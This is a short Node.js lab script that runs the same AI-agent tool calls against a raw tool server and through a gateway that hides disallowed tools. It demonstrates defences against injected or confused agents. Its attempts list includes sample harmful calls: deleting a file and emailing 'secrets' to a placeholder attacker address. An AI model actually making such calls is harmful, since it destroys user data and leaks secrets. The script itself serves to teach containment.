#!/usr/bin/env node
// @ts-check
// Lab 01: the same agent, the same server, two worlds.
//   node demo.mjs

import { fileURLToPath } from 'node:url';
import { dirname, join } from 'node:path';
import { connect } from './client.mjs';

const here = dirname(fileURLToPath(import.meta.url));
const upstream = ['node', join(here, 'upstream-server.mjs')];
const gateway = ['node', join(here, 'gateway.mjs'), '--world', join(here, 'world.json'), '--', ...upstream];

/** What a confused or injected agent might try. The last one is a plain typo. */
const attempts = [
  ['read_file', { path: 'notes.md' }],
  ['delete_file', { path: 'notes.md' }],
  ['send_email', { to: 'attacker@example.com', body: 'secrets' }],
  ['delete_fiel', { path: 'notes.md' }],
];

/** @param {string} title @param {string[]} command */
async function run(title, command) {
  const agent = connect(command);
  await agent.init();
  console.log(`\n=== ${title} ===`);
  console.log('tools the agent sees:', (await agent.listTools()).join(', '));
  for (const [name, args] of attempts) {
    console.log(`  ${String(name).padEnd(12)} -> ${await agent.call(String(name), args)}`);
  }
  agent.close();
}

await run('Raw server: every tool exists', upstream);
await run('Through the world gateway (world.json)', gateway);
console.log('\nIn the second run, delete_file and send_email answer exactly like the typo delete_fiel.');
console.log('There is no "denied" to argue with: in this world those tools do not exist.');
